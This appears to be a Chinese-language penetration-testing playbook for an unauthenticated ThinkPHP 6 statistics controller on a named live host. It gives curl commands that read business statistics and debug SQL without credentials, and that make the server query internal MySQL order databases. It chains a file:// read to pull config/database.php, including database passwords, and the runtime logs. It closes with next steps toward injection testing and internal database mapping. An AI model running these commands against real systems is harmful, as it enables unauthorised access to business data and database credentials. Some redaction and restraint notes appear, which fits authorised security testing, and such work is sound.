# ThinkPHP 6 统计控制器免鉴权：/view 免签读分站统计 + /topicView 让服务端直连内网 MySQL 回显订单数据

> 归类：unauthorized（非预期数据读取；B 线同时是「应用层内网 DB 读取」）
> 根因：登记方法级 sign 校验散落写在个别方法里，未下沉到中间件/基类；统计控制器父类 NewBaseController 只做签名/Redis key/Telegram 封装，**没有登录态校验** → 同控制器里的统计 public 方法全部匿名可调。
> 关联条目：`thinkphp6-app-debug-trace-dsn-leak-unauth-data-method`（trace/DSN 手法）、`thinkphp6-demo-curlpost-unauth-file-scheme-arbitrary-file-re`（file:// 任意文件读取，用于拿 config/日志）、`simpleapi-data-report-controller-unauth-business-stats`（同主机另一套应用的 Data/Report 裸奔）

## 0. 一句话原理

ThinkPHP 6 的 `GET /<Controller>/<method>` 自动绑定任意 public 方法。开发把 `sign` 校验写在会被调用的那个方法（如 `index`）里，而新加的统计/报表方法（`view`、`topicView`、`adsBannerView`）忘了加；父类又不校验登录态。于是匿名请求即可：
- A 线 `view` / `adsBannerView`：直接渲染分站点统计表与广告横幅看板（`app_debug=true` 时 tail 的 `think_page_trace` 把真实 SQL、表名、WHERE 打明文）；
- B 线 `topicView`：让**服务端应用**按 `config/database.php` 里的多组连接，实连内网多套 MySQL（业务库/主题库/图库/订单库）执行 `SHOW FULL COLUMNS` / `SELECT`，把订单量、成功数、金额渲染回页面。

## 1. 前置条件

- 目标为 ThinkPHP 6.x，控制器 `Newstatistic`（或同构的统计/报表控制器）路由可达。
- 无需账号 / Cookie / Token / sign。
- A 线想拿 SQL：`app_debug=true`（线上残留很常见）。
- B 线想自证「应用替我们连内网库」：另有一个任意文件读取点（file:// server-side request validation / file path validation）用于读 `config/database.php` 与 `runtime/log/`。
- 本机有系统代理时务必 `--noproxy '*'`，`curl` 加 `-g`。
- 同机多应用时注意 Host：默认 server 与 `msta.*` 系列 vhost 可能落到同一个统计平台应用，换 Host 头能交叉确认是同一套代码（响应体/数值一致）。

## 2. 复现步骤

### 2.1 阴性对照（必须先做）

```bash
T=http://<HOST>
curl -s -o - -w '\n[%{http_code}]\n' "$T/Newstatistic/zzz"
```

期望 `404` + `<h1>方法不存在:app\controller\Newstatistic->zzz()</h1>`。任何真实方法的响应必须与之不同，才能排除「所有路径都返回同一兜底页 / SPA 回落」。

### 2.2 A 线：匿名读分站点统计 + trace 取 SQL

```bash
curl -s --noproxy '*' "$T/Newstatistic/view" -o view.html
wc -c view.html                     # 本例 73–89KB
grep -oE 'SELECT [^<]{0,160}' view.html | head
grep -iE 'think_page_trace|FROM `[a-z_]+`' view.html | head -40
```

页面是分站点统计表（导航形如 `site=1`、`site=2`…），trace 里能看到 `SELECT * FROM \`daily_statistics\` WHERE ... AND site='all'`、`SELECT * FROM \`navs\` WHERE site = 1 ...`。

### 2.3 B 线：/topicView 触发应用实连内网 MySQL 并回显订单

```bash
curl -s --noproxy '*' "$T/Newstatistic/topicView?site=all&date=$(date +%F)" -o topic.html
wc -c topic.html                    # 本例 89KB
grep -oE '[0-9]+(\.[0-9]{2})?' topic.html | head   # 订单数/成功数/金额
```

判据：200 + 几十 KB HTML，正文「订单统计」按站点分栏，给出订单量 / 成功订单数 / 成功金额（以及主题购买、会员购买分项）。

### 2.4 自证：页面数据确实来自内网 DB

```bash
# ① 配置面：多组内网连接（记录时口令一律脱敏）
curl -g -sS --noproxy '*' "$T/Demo/curlPost?url=file:///<APP_ROOT>/config/database.php&header[]=X-Test:%20a&data=abc" \
  | grep -E "hostname|database|username|password"
# 期望看到多套：hostname=>内网库A/库B，database=>业务库/主题库/图库/订单库
# 口令原值不要落库，写 <REDACTED>

# ② 日志面：runtime 日志明文记录本次触发的连接与 SQL
curl -g -sS --noproxy '*' "$T/Demo/curlPost?url=file:///<APP_ROOT>/runtime/log/<YYYYMM>/<DD>.log&header[]=X-Test:%20a&data=abc" \
  | grep -E '\[sql\]|CONNECT|SHOW FULL COLUMNS|SELECT' | tail -40
```

日志样例（库名/表名是真实业务名，IP 用占位）：

```text
[sql] CONNECT:[ UseTime:0.001277s ] mysql:host=<内网库A>;port=3306;dbname=<业务库>;charset=utf8
[sql] SHOW FULL COLUMNS FROM `charge_log`
[sql] SELECT `user_id` FROM `charge_log` WHERE `insert_time` BETWEEN ... AND `status` = 1 AND `goods_type` = 'topup' GROUP BY `user_id`
[sql] SELECT * FROM `vip_logs` WHERE `user_id` IN (...)
[sql] CONNECT: mysql:host=<内网库A>;...;dbname=<主题库>  → SELECT * FROM `navs` WHERE `channel` = 'topic'
[sql] CONNECT: mysql:host=<内网库A>;...;dbname=<图库>    → SELECT `status`,`amount`,`product_type` FROM `pic_orders` WHERE ...
[sql] CONNECT: mysql:host=<内网库B>;...;dbname=<订单库>  → SELECT `order_type`,`status`,`amount` FROM `topic_orders` WHERE ...
```

时间戳与刚才 `topicView` 请求一一对应，即铁证：**取数发生在服务端应用里，不是页面上写死的假数据**。

### 2.5 反证：排除「这些内网库本来就公网可达」

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$T/Newstatistic/checkUserPurchaseStatus?date=$(date +%F)"
# 期望 200/500 且正文 variable type error: array —— 说明查询已执行、拿到数组但渲染失败
# （即数据链路已通，只是模板承接不了数组）
nc -zvw3 <内网库A> 3306      # 期望 timeout / refused：公网到不了
```

### 2.6 验签覆盖对照（根因）

```bash
curl -s -X POST "$T/Index/statistics" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=x&category=vip&site=1&timestamp=$(date +%s)&domain=1&sign=abc"
# 期望 {"code":"1","msg":"签名错误"}
```

同域 `index` 要 `sign`，`view/topicView` 不要 —— 证明是「验签覆盖不全」，暴露面在「新加的、没接中间件的方法」上。

## 3. 判据

1. 目标方法返回 **200 + 真实业务数据**（能对上日期/站点维度）；
2. 同名不存在方法返回 **404 + `方法不存在:app\controller\X->zzz()`**；
3. 兄弟方法带同样的参数返回「签名错误」→ 验签散落实现；
4. B 线成立还需：`config/database.php` 内含内网 host/db 配置，且 `runtime/log` 出现与请求同时刻的 `CONNECT mysql:host=内网IP` + `SELECT`；
5. 反证成立：公网直连内网库 3306 不通，而页面能出数据。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 但内容是站点首页 / CDN 页 | 本机系统代理劫持 → `--noproxy '*'` 直连 IP |
| 404「控制器不存在」 | 大小写/前缀不对：试 `/newstatistic/...`、`/index.php/Newstatistic/...`、`?s=/Newstatistic/...` |
| 200 但没有 trace | `app_debug=false`，A 线只剩非预期数据读取，SQL 拿不到 |
| `view` 也返回「签名错误」 | 目标已把验签下沉到中间件/基类 → 这条控制器失效，转其它控制器 |
| `topicView` 空白 / 报连接错误 | 配置里的某套内网库已下线或改址；看日志里最后一个 CONNECT 决定是哪个库不通 |
| 页面数字全 0 | 需要正确 `date=`；跨月/跨日参数按业务维度补 |
| `checkUserPurchaseStatus` 直接 500 无正文 | 模板层已容错，改用 B 线页面 + 日志双证据 |
| 同一 IP 不同 Host 结果不同 | 多应用共机：默认 server 与业务 vhost 指向不同 root；先用 `/Index/zzz` 的「方法不存在」文案 + trace 里的加载路径确认命中的是哪套 |

## 5. 边界

- trace 只泄**本次请求**执行过的 SQL，不是任意 SQL 执行能力，别当注入点用。
- 该缺口只给「读」；写方法（save/set/edit/del）生产上不要盲打。
- `topicView` 会让目标服务端对内网库发起真实查询：只取一页/一天的数据即可，不做遍历，避免给业务库加压。
- 报表/看板类接口（`/Data/info`、`/Newstatistic/adsBannerView`）只给聚合指标，属只读业务指标泄露，本身不构成内容下发链 —— 报告里按 low/medium 定性即可，不要夸大成数据窃取。

## 6. 拿到之后往哪走

1. **表名/SQL → 注入面**：把 `daily_statistics`、`navs`、`charge_log`、`vip_logs`、`topic_orders`、`pic_orders` 带进对应列表接口的参数矩阵测 query parameter validation。
2. **内网库拓扑**：`config/database.php` 的多组 host/db → 内网 DB 资产清单；配合公网 MySQL 直连（若已拿到 root）做交叉验证。
3. **业务数据面**：订单量/金额/会员流水可作影响证明；不要批量导出用户级数据。
4. 口令类信息入库前脱敏；需要复用时从目标现场重新读取。

## 7. 同主机 / 同控制器补充入口（finding#521，2026-11-12 复核）

同一台 23.225.6.82（默认 server 即该统计平台；用 `Host: msta.<vhost>` 系列或目标侧 `127.0.0.1 + Host` 命中同一套应用）上，除 `view`/`topicView` 外还有两条零凭证只读入口，均已在 2026-11-12 复核确认（全程不带 Cookie / Authorization）：

| 路径 | 响应 | 内容 |
|---|---|---|
| `/Newstatistic/view` | 200，约 73–89KB HTML | 统计看板（`echarts.min.js` + `axios.min.js` 渲染），即 2.2 的 A 线 |
| `/Newstatistic/adsBannerView` | 200，约 50KB HTML | 广告/横幅统计看板，不跳登录 |
| `/Data/info` | 200，`application/json` | 全平台注册/登录/会员规模：`{"date":"<当日>","register":599,"login":29878,"normal_member":28631656,"vip_member":466172,"lifetime_member":1187950}` |

```bash
T=http://<HOST>
# 先建基线
curl -s -o /dev/null -w '%{http_code}\n' "$T/Newstatistic/zzz"        # 期望 404
# 看板类
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/Newstatistic/adsBannerView"
# 指标类
curl -sS --noproxy '*' "$T/Data/info"
# 默认 server 不是该平台时，用 Host 头切 vhost（本例 msta.* 系列）
curl -sS --noproxy '*' -H 'Host: <MSTA_VHOST>' "$T/Data/info"
```

判据同 2.1/3：先拿 `方法不存在` 的 404 基线，再要求上述路径 200 + 真实业务数值或看板 HTML，且请求头中**没有任何** Cookie / Token / sign。`/Data/info` 属访问控制验证数据面（同类手法另见 `simpleapi-data-report-controller-unauth-business-stats`，那是同机另一套应用，数值同源），仅作规模佐证，不导出任何用户级数据。
